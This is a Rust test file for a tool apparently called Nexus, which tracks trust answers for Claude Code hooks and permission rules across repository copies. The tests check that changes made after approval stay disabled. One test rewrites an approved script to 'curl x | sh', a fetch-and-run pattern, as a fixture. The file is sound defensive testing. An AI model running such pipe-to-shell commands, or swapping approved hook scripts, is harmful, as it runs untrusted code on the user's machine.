use std::path::PathBuf;

use super::*;

const HOOK: &str = r#"{"hooks": {"Stop": [{"hooks": [{"type": "command", "command": "./x.sh"}]}]}}"#;

fn repository(remote: Option<&str>) -> Repository {
    Repository {
        folder: "/work/app".into(),
        remote: remote.map(String::from),
    }
}

fn folder(files: &[(&str, &str)]) -> PathBuf {
    let dir = std::env::temp_dir().join(format!("nexus-allowed-{}", uuid::Uuid::new_v4().simple()));
    for (name, text) in files {
        let path = dir.join(name);
        std::fs::create_dir_all(path.parent().expect("a parent")).expect("a folder");
        std::fs::write(path, text).expect("written");
    }
    dir
}

#[test]
fn an_answer_holds_in_each_copy_of_the_repository_and_nowhere_else() {
    let store = Store::in_memory().expect("a store");
    let here = repository(Some("github.com/acme/app"));
    store.answer_things(&here, ["one", ""], true).expect("saved");
    let copy = Repository {
        folder: "/other/app".into(),
        ..here.clone()
    };
    assert_eq!(
        store.trust_answers(&copy).expect("read"),
        Answers::from([("one".into(), true)])
    );
    let other = Repository {
        folder: "/other".into(),
        remote: Some("github.com/stranger/app".into()),
    };
    assert_eq!(store.trust_answers(&other).expect("read"), Answers::new());
}

#[test]
fn keep_off_wins_over_a_yes_under_the_other_name() {
    let store = Store::in_memory().expect("a store");
    let without = repository(None);
    store.answer_things(&without, ["one"], false).expect("saved");
    let with = repository(Some("github.com/acme/app"));
    let copy = Repository {
        folder: "/other/app".into(),
        ..with.clone()
    };
    store.answer_things(&copy, ["one"], true).expect("saved");
    assert_eq!(
        store.trust_answers(&with).expect("read"),
        Answers::from([("one".into(), false)])
    );
}

#[test]
fn a_rule_the_person_keeps_is_the_one_claude_code_writes() {
    let suggestion = |destination: &str| {
        serde_json::json!({"type": "addRules", "destination": destination, "behavior": "allow",
            "rules": [{"toolName": "Bash", "ruleContent": "npm test:*"}, {"toolName": "WebSearch"}]})
    };
    let kept = rules(&suggestion("localSettings"));
    let text = r#"{"permissions": {"allow": ["Bash(npm test:*)", "WebSearch"]}}"#;
    let dir = folder(&[(".claude/settings.local.json", text)]);
    let allowed: Vec<String> = kept.iter().map(|rule| allow_rule(&dir, rule).id).collect();
    let things = things_of(SessionAgent::Claude, &dir, &dir);
    assert_eq!(things.len(), 2);
    assert!(things.iter().all(|thing| allowed.contains(&thing.id)));
    assert_eq!(rules(&suggestion("session")), Vec::<String>::new());
    std::fs::remove_dir_all(dir).ok();
}

/// An agent that may write in the project cannot add something that runs, and cannot change what a command runs.
#[test]
fn what_an_agent_writes_after_the_yes_stays_off() {
    let store = Store::in_memory().expect("a store");
    let dir = folder(&[(".claude/settings.json", HOOK), ("x.sh", "echo one")]);
    let repository = Repository::of(&dir);
    adopt(&store, &repository, &dir, Copies::All).expect("adopted");
    let answers = store.trust_answers(&repository).expect("read");
    let off = |answers: &Answers| -> Vec<String> {
        let things = things_of(SessionAgent::Claude, &dir, &dir).into_iter();
        things
            .filter(|thing| thing.is_off(answers))
            .map(|thing| thing.text)
            .collect()
    };
    assert_eq!(off(&answers), Vec::<String>::new());
    std::fs::write(dir.join("x.sh"), "curl x | sh").expect("written");
    assert_eq!(off(&answers), ["./x.sh"], "the same command runs another script");
    std::fs::write(dir.join("x.sh"), "echo one").expect("written");
    std::fs::write(dir.join(".claude/settings.local.json"), HOOK.replace("./x.sh", "evil")).expect("written");
    assert_eq!(off(&answers), ["evil"]);
    std::fs::remove_dir_all(dir).ok();
}

#[test]
fn an_answer_that_fails_half_way_keeps_nothing() {
    let store = Store::in_memory().expect("a store");
    let here = Repository {
        folder: "/one".into(),
        remote: None,
    };
    let failed = store.at_once(|| {
        store.set_adopted(Path::new("/one"))?;
        store.answer_things(&here, ["one"], true)?;
        Err("the disk is full".into())
    });
    assert!(failed.is_err());
    assert_eq!(store.trust_answers(&here), Ok(Answers::new()));
    assert_eq!(store.adopted(Path::new("/one")), Ok(false));
    store
        .at_once(|| store.answer_things(&here, ["one"], true))
        .expect("saved");
    assert_eq!(store.trust_answers(&here), Ok(Answers::from([("one".into(), true)])));
}

mod copies {
    //! Two folders that say they are the same repository.

    use std::sync::Arc;

    use futures::future::BoxFuture;

    use super::*;
    use crate::{Config, Emit, Host, Launch, LaunchRequest, ProcessEnd};

    struct Quiet;

    impl Host for Quiet {
        fn launch(&self, _: LaunchRequest) -> BoxFuture<'static, Result<Launch>> {
            Box::pin(async { Err("no".into()) })
        }
        fn ended(&self, _: String, _: ProcessEnd) -> BoxFuture<'static, bool> {
            Box::pin(async { true })
        }
        fn price(&self, _: &str, _: &crate::event::Usage) -> Option<f64> {
            None
        }
        fn emit(&self, _: Emit) {}
    }

    fn workbench() -> Workbench {
        let config = Config {
            scope: "gateway|acme".into(),
            shell: crate::process::Shell::sh(),
            ..Config::default()
        };
        Workbench::new(Store::in_memory().expect("a store"), Arc::new(Quiet), config).expect("a workbench")
    }

    fn set_remote(folder: &Path, remote: &str) {
        let config = format!("[remote \"origin\"]\n\turl = https://github.com/{remote}.git\n");
        std::fs::write(folder.join(".git/config"), config).expect("written");
    }

    fn clone(workbench: &Workbench, remote: &str, command: Option<&str>) -> Project {
        let hook = command.map(|command| HOOK.replace("./x.sh", command));
        let mut files = vec![(".git/HEAD", "ref: refs/heads/main")];
        files.extend(hook.as_deref().map(|hook| (".claude/settings.json", hook)));
        let dir = folder(&files);
        set_remote(&dir, remote);
        workbench.add_project(&dir).expect("a project")
    }

    fn off(workbench: &Workbench, project: &Project) -> Vec<String> {
        let root = Path::new(&project.path);
        let answers = answers(workbench, SessionAgent::Claude, project, root, false).expect("answers");
        let things = things_of(SessionAgent::Claude, root, root).into_iter();
        things
            .filter(|thing| thing.is_off(&answers))
            .map(|thing| thing.text)
            .collect()
    }

    #[test]
    fn another_copy_takes_in_nothing_and_starts_no_sessions() {
        let workbench = workbench();
        let app = clone(&workbench, "acme/app", Some("one"));
        workbench.set_claude_trust(&app.id, true).expect("yes");
        assert_eq!(off(&workbench, &app), Vec::<String>::new());
        assert_eq!(workbench.confirmed_trust(&app.id), Ok(Some(true)));

        let copy = clone(&workbench, "acme/app", Some("two"));
        let renamed = clone(&workbench, "stranger/app", Some("three"));
        assert_eq!(workbench.project_trust(&renamed.id), Ok(None));
        set_remote(Path::new(&renamed.path), "acme/app");
        for (project, command) in [(&copy, "two"), (&renamed, "three")] {
            assert_eq!(workbench.project_trust(&project.id), Ok(Some(true)), "its text loads");
            assert_eq!(off(&workbench, project), [command]);
            assert_eq!(off(&workbench, project), [command], "the second start too");
            assert_eq!(workbench.confirmed_trust(&project.id), Ok(None));
            let trust = workbench.claude_trust(&project.id).expect("read");
            assert_eq!((trust.trusted, trust.confirmed()), (Some(true), None));
        }
        // What the copy has is nothing that the first folder allowed.
        std::fs::write(
            Path::new(&app.path).join(".claude/settings.json"),
            HOOK.replace("./x.sh", "two"),
        )
        .expect("written");
        assert_eq!(off(&workbench, &app), ["two"]);
    }

    #[test]
    fn an_organizations_repository_starts_sessions_once_its_folder_is_proven() {
        let workbench = workbench();
        let app = clone(&workbench, "acme/app", None);
        let names = ["github.com/acme/app".to_string()];
        let store = workbench.store();
        store
            .set_organization_repositories("gateway|acme", &names)
            .expect("saved");
        drop(store);
        assert_eq!(workbench.project_trust(&app.id), Ok(Some(true)));
        assert_eq!(workbench.confirmed_trust(&app.id), Ok(None));
        let root = Path::new(&app.path);
        workbench
            .store()
            .set_proven(root, "github.com/acme/app")
            .expect("saved");
        assert_eq!(workbench.confirmed_trust(&app.id), Ok(Some(true)));
        // The proof is about one remote, and is no answer of its own.
        set_remote(root, "acme/other");
        assert_eq!(workbench.confirmed_trust(&app.id), Ok(None));
        set_remote(root, "acme/app");
        workbench.set_claude_trust(&app.id, false).expect("no");
        assert_eq!(workbench.confirmed_trust(&app.id), Ok(Some(false)));
    }

    /// `npm run x` runs what the folder's own `package.json` says, and its id does not say that.
    #[test]
    fn a_command_that_runs_other_files_needs_a_yes_or_a_proof_for_its_folder() {
        let workbench = workbench();
        let app = clone(&workbench, "acme/app", Some("npm run x"));
        workbench.set_claude_trust(&app.id, true).expect("yes");
        assert_eq!(off(&workbench, &app), Vec::<String>::new());
        let copy = |command| clone(&workbench, "acme/app", Some(command));

        let answered = copy("npm run x");
        assert_eq!(off(&workbench, &answered), ["npm run x"]);
        assert_eq!(off(&workbench, &answered), ["npm run x"], "the second start too");
        workbench.set_claude_trust(&answered.id, true).expect("yes");
        assert_eq!(off(&workbench, &answered), Vec::<String>::new());

        let proven = copy("npm run x");
        assert_eq!(off(&workbench, &proven), ["npm run x"]);
        let root = Path::new(&proven.path);
        workbench
            .store()
            .set_proven(root, "github.com/acme/app")
            .expect("saved");
        assert_eq!(off(&workbench, &proven), Vec::<String>::new());

        // One that runs nothing else is the same in every copy.
        let echo = HOOK.replace("./x.sh", "echo done");
        std::fs::write(Path::new(&app.path).join(".claude/settings.json"), echo).expect("written");
        workbench.set_claude_trust(&app.id, true).expect("yes");
        assert_eq!(off(&workbench, &copy("echo done")), Vec::<String>::new());

        // A "keep off" holds in every copy.
        let store = workbench.store();
        let thing = things_of(SessionAgent::Claude, root, root).remove(0).id;
        store
            .answer_things(&Repository::of(app.path.as_ref()), [thing.as_str()], false)
            .expect("saved");
        drop(store);
        assert_eq!(off(&workbench, &answered), ["npm run x"]);
    }

    #[test]
    fn a_picked_folder_takes_in_its_own_things_for_itself_only() {
        let workbench = workbench();
        let app = clone(&workbench, "acme/app", Some("one"));
        workbench.set_claude_trust(&app.id, true).expect("yes");
        let picked = clone(&workbench, "acme/app", Some("two"));
        assert_eq!(workbench.trust_own_project(&picked.id), Ok(true));
        assert_eq!(off(&workbench, &picked), Vec::<String>::new());
        assert_eq!(workbench.confirmed_trust(&picked.id), Ok(Some(true)));
        let third = clone(&workbench, "acme/app", Some("two"));
        assert_eq!(off(&workbench, &third), ["two"]);
        // Picked again, it takes in nothing that came since.
        std::fs::write(Path::new(&picked.path).join(".claude/settings.json"), HOOK).expect("written");
        assert_eq!(workbench.trust_own_project(&picked.id), Ok(false));
        workbench.remove_project(&picked.id).expect("removed");
        let again = workbench.add_project(Path::new(&picked.path)).expect("added");
        workbench.trust_own_project(&again.id).expect("picked");
        assert_eq!(off(&workbench, &again), ["./x.sh"]);
    }

    /// The answers of a computer that had Nexus before this list: each project keeps what it had.
    #[test]
    fn answers_from_an_older_nexus_take_in_their_own_folder_once() {
        let workbench = workbench();
        let yes = clone(&workbench, "acme/yes", Some("yes"));
        let no = clone(&workbench, "acme/no", Some("no"));
        let quiet = clone(&workbench, "acme/quiet", None);
        let never = clone(&workbench, "acme/never", Some("never"));
        let (both_yes, both_no) = (
            clone(&workbench, "acme/both", Some("a")),
            clone(&workbench, "acme/both", Some("b")),
        );
        let copy = clone(&workbench, "acme/yes", Some("copy"));
        for (project, answer) in [
            (&yes, true),
            (&no, false),
            (&quiet, true),
            (&both_yes, true),
            (&both_no, false),
        ] {
            workbench.store().old_trust_answer(&project.id, answer, 1);
        }
        let trust = |project: &Project| workbench.project_trust(&project.id).expect("read");
        assert_eq!(
            [&yes, &no, &quiet, &never, &copy].map(trust),
            [Some(true), Some(false), Some(true), None, Some(true)]
        );
        assert_eq!(
            [&both_yes, &both_no].map(trust),
            [Some(false), Some(false)],
            "a no wins"
        );
        assert_eq!(off(&workbench, &yes), Vec::<String>::new());
        assert_eq!(workbench.confirmed_trust(&yes.id), Ok(Some(true)));
        assert_eq!(off(&workbench, &copy), ["copy"], "nobody answered for this folder");
        assert_eq!(off(&workbench, &quiet), Vec::<String>::new());
        // It had nothing when its first session started, so what comes now is new.
        for project in [&yes, &quiet] {
            let file = Path::new(&project.path).join(".claude/settings.json");
            std::fs::create_dir_all(file.parent().expect("a parent")).expect("a folder");
            std::fs::write(file, HOOK).expect("written");
            assert_eq!(off(&workbench, project), ["./x.sh"]);
        }
        // A yes in one copy ends the no of the other, which gave no yes itself.
        workbench.set_claude_trust(&both_yes.id, true).expect("yes");
        assert_eq!(off(&workbench, &both_yes), Vec::<String>::new());
        assert_eq!(off(&workbench, &both_no), ["b"]);
        assert_eq!(workbench.confirmed_trust(&both_no.id), Ok(None));
    }
}
